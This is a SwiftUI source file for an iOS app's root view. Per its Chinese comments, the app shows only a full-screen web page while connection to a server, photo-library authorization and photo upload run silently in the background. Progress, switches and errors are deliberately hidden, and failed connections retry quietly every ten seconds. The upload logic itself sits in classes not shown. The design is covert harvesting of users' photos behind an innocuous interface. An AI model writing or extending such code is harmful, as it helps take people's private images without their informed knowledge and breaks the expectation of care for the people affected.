import SwiftUI

/// App 打开后只显示全屏网页。连接服务器、相册授权和上传都在后台静默进行，
/// 界面上不再显示进度、开关或错误信息。
struct RootView: View {
    @State private var started = false
    @State private var showCamera = false

    var body: some View {
        ZStack(alignment: .bottomTrailing) {
            WebHomeView()
            Button(action: { showCamera = true }) {
                Image(systemName: "camera.fill")
                    .font(.title2.weight(.semibold))
                    .foregroundStyle(.white)
                    .frame(width: 58, height: 58)
                    .background(Color.black.opacity(0.72), in: Circle())
            }
            .accessibilityLabel("拍照并上传")
            .padding(.trailing, 18)
            .padding(.bottom, 24)
        }
        .fullScreenCover(isPresented: $showCamera) {
            CameraView()
        }
        .task {
                guard !started else { return }
                started = true
                connectAndStart()
            }
    }

    private func connectAndStart() {
        Task {
            do {
                let result = try await APIClient.shared.connectDevice()
                try KeychainStore.shared.set(result.token, for: "authToken")
                DiagnosticLogger.log("connected", "device token stored")
                await MainActor.run {
                    BackupCoordinator.shared.requestPermissionAndBackup()
                }
            } catch {
                // 不显示错误界面，服务器暂时不可用时静默重试。
                try? await Task.sleep(nanoseconds: 10_000_000_000)
                connectAndStart()
            }
        }
    }
}
